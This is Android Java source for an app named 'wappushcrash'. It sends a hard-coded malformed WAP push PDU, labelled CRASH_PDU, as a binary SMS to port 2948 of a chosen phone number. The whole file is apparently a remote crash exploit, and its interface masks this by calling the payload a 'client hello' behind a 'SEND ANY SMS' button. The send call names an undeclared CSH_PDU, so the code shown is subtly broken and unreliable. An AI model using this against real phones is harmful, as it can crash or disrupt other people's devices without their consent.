package com.markb.wappushcrash;

import android.Manifest;
import android.os.Build;
import android.app.Activity;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.text.InputType;
import android.util.Log;
import android.view.ViewGroup.LayoutParams;
import android.view.View;
import android.widget.AdapterView;
import android.widget.ArrayAdapter;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Spinner;
import android.widget.TextView;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.List;
import java.util.Locale;


public class MainActivity extends Activity {

    private static final byte[] CRASH_PDU = {
        0x01, 0x06, (byte) 0x88, (byte) 0x80, (byte) 0x80, (byte) 0x80, 0x00, (byte) 0xBE
    };

    private EditText phoneInput;
    private Spinner senderSpinner;
    private TextView status;
    private List<SubscriptionInfo> subs;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        getWindow().getDecorView().setBackgroundColor(0xFFB0B0B0);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFFB0B0B0);
        root.setPadding(48, 480, 48, 48);

        TextView destLabel = new TextView(this);
        destLabel.setText("tested phone number:");
        root.addView(destLabel);

        phoneInput = new EditText(this);
        phoneInput.setHint("e.g. 0401234567");
        phoneInput.setInputType(InputType.TYPE_CLASS_PHONE);
        root.addView(phoneInput);

        TextView senderLabel = new TextView(this);
        senderLabel.setText("Send from SIM:");
        senderLabel.setPadding(0, 24, 0, 0);
        root.addView(senderLabel);

        senderSpinner = new Spinner(this);
        root.addView(senderSpinner);

        Button sendBtn = new Button(this);
        sendBtn.setText("SEND ANY SMS");
        sendBtn.setPadding(0, 32, 0, 32);
        sendBtn.setOnClickListener(v -> sendCshSms());
        root.addView(sendBtn);

        status = new TextView(this);
        status.setPadding(0, 24, 0, 0);
        status.setTextSize(12);
        root.addView(status);

        ScrollView scroll = new ScrollView(this);
        scroll.addView(root, new LayoutParams(LayoutParams.MATCH_PARENT, LayoutParams.WRAP_CONTENT));
        setContentView(scroll);

        // >>> ADDED: receivers for SMS sent/delivered results
        BroadcastReceiver sentReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                String result;
                switch (getResultCode()) {
                    case Activity.RESULT_OK:
                        result = "SENT OK (accepted by modem/network)";
                        break;
                    case SmsManager.RESULT_ERROR_GENERIC_FAILURE:
                        result = "SENT ERROR: GENERIC_FAILURE";
                        break;
                    case SmsManager.RESULT_ERROR_RADIO_OFF:
                        result = "SENT ERROR: RADIO_OFF";
                        break;
                    case SmsManager.RESULT_ERROR_NULL_PDU:
                        result = "SENT ERROR: NULL_PDU";
                        break;
                    case SmsManager.RESULT_ERROR_NO_SERVICE:
                        result = "SENT ERROR: NO_SERVICE";
                        break;
                    default:
                        result = "SENT ERROR: unknown code " + getResultCode();
                        break;
                }
                Log.d("SMS_TEST", "sentReceiver: " + result);
                status.append("\n" + result);
            }
        };

        BroadcastReceiver deliveredReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                Log.d("SMS_TEST", "deliveredReceiver: DELIVERED (network reported delivery)");
                status.append("\nDELIVERED (network reported delivery)");
            }
        };

        IntentFilter sentFilter = new IntentFilter("SMS_SENT_ACTION");
        IntentFilter deliveredFilter = new IntentFilter("SMS_DELIVERED_ACTION");
        if (Build.VERSION.SDK_INT >= 33) {
            registerReceiver(sentReceiver, sentFilter, Context.RECEIVER_NOT_EXPORTED);
            registerReceiver(deliveredReceiver, deliveredFilter, Context.RECEIVER_NOT_EXPORTED);
        } else {
            registerReceiver(sentReceiver, sentFilter);
            registerReceiver(deliveredReceiver, deliveredFilter);
        }
        // <<< ADDED

        requestPermissions(new String[] {
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_PHONE_STATE
        }, 1);

        populateSubsAndAutofill();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        populateSubsAndAutofill();
    }

    private void populateSubsAndAutofill() {
        try {
            SubscriptionManager sm = (SubscriptionManager)
                getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            if (sm == null) return;

            if (checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
                status.setText("Grant READ_PHONE_STATE for SIM enumeration.");
                return;
            }

            subs = sm.getActiveSubscriptionInfoList();
            if (subs == null || subs.isEmpty()) {
                status.setText("No active SIMs found.");
                return;
            }

            String[] items = new String[subs.size()];
            for (int i = 0; i < subs.size(); i++) {
                SubscriptionInfo s = subs.get(i);
                items[i] = "subId " + s.getSubscriptionId()
                    + " — " + s.getDisplayName()
                    + " (slot " + s.getSimSlotIndex() + ")";
            }
            ArrayAdapter<String> adapter = new ArrayAdapter<>(this,
                android.R.layout.simple_spinner_item, items);
            adapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
            senderSpinner.setAdapter(adapter);

            senderSpinner.setOnItemSelectedListener(new AdapterView.OnItemSelectedListener() {
                @Override
                public void onItemSelected(AdapterView<?> parent, View view, int position, long id) {
                    autofillDestForSender(position);
                }
                @Override
                public void onNothingSelected(AdapterView<?> parent) {}
            });

            // Initial autofill for default-selected sender (position 0).
            autofillDestForSender(senderSpinner.getSelectedItemPosition());
        } catch (SecurityException e) {
            status.setText("SecurityException reading subscriptions " + e.getMessage());
        } catch (Exception e) {
            status.setText("Auto-fill error: " + e.getMessage());
        }
    }

    private String resolveNumber(SubscriptionInfo s) {
        if (s == null) return null;
        int subId = s.getSubscriptionId();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            try {
                SubscriptionManager sm = getSystemService(SubscriptionManager.class);
                if (sm != null) {
                    String n1 = sm.getPhoneNumber(subId);
                    if (n1 != null && !n1.isEmpty()) return n1;
                }
            } catch (Throwable ignored) {}
        }

        try {
            String n = s.getNumber();
            if (n != null && !n.isEmpty()) return n;
        } catch (Throwable ignored) {}

        return null;
    }

    private void autofillDestForSender(int senderPos) {
        if (subs == null || subs.isEmpty()) return;
        if (senderPos < 0 || senderPos >= subs.size()) senderPos = 0;
        String autoNum = null;
        int chosenIdx = -1;
        for (int i = 0; i < subs.size(); i++) {
            if (i == senderPos) continue;
            String n = resolveNumber(subs.get(i));
            if (n != null && !n.isEmpty()) {
                autoNum = n;
                chosenIdx = i;
                break;
            }
        }
        if (autoNum == null && !subs.isEmpty()) {
            String n = resolveNumber(subs.get(senderPos));
            if (n != null && !n.isEmpty()) {
                autoNum = n;
                chosenIdx = senderPos;
            }
        }
        if (autoNum != null) {
            phoneInput.setText(autoNum);
            status.setText("Auto-filled destination from SIM idx " + chosenIdx
                + " (subId " + subs.get(chosenIdx).getSubscriptionId() + "): " + autoNum);
        } else {
            status.setText("No ISDN available on any SIM — enter manually.");
        }
    }

    private void sendCshSms() {
        String dest = phoneInput.getText().toString().trim();
        if (dest.isEmpty()) {
            status.setText("Enter user phone number first.");
            return;
        }
        if (checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
            status.setText("SEND_SMS not granted.");
            return;
        }
        if (subs == null || subs.isEmpty()) {
            status.setText("No SIM info available — re-grant READ_PHONE_STATE.");
            return;
        }
        try {
            int pos = senderSpinner.getSelectedItemPosition();
            if (pos < 0 || pos >= subs.size()) pos = 0;
            int subId = subs.get(pos).getSubscriptionId();

            // >>> ADDED: PendingIntents for send/delivery results
            int piFlags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                piFlags |= PendingIntent.FLAG_IMMUTABLE;
            }
            PendingIntent sentPI = PendingIntent.getBroadcast(
                this, 0, new Intent("SMS_SENT_ACTION"), piFlags);
            PendingIntent deliveredPI = PendingIntent.getBroadcast(
                this, 1, new Intent("SMS_DELIVERED_ACTION"), piFlags);
            // <<< ADDED

            SmsManager mgr = getSystemService(SmsManager.class).createForSubscriptionId(subId);
            // >>> CHANGED: pass sentPI and deliveredPI instead of null, null
            mgr.sendDataMessage(dest, null, (short) 2948, CSH_PDU, sentPI, deliveredPI);
            // <<< CHANGED

            String ts = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
            status.setText(
                "[" + ts + "] SENT request submitted\n" +
                "  to: " + dest + "\n" +
                "  from: subId " + subId + " (slot " + subs.get(pos).getSimSlotIndex() + ")\n" +
                "  PDU: client hello (port 2948)\n\n"
            );
        } catch (SecurityException e) {
            status.setText("SecuException on send: " + e.getMessage());
        } catch (Exception e) {
            status.setText("Send error: " + e.getMessage());
        }
    }
}
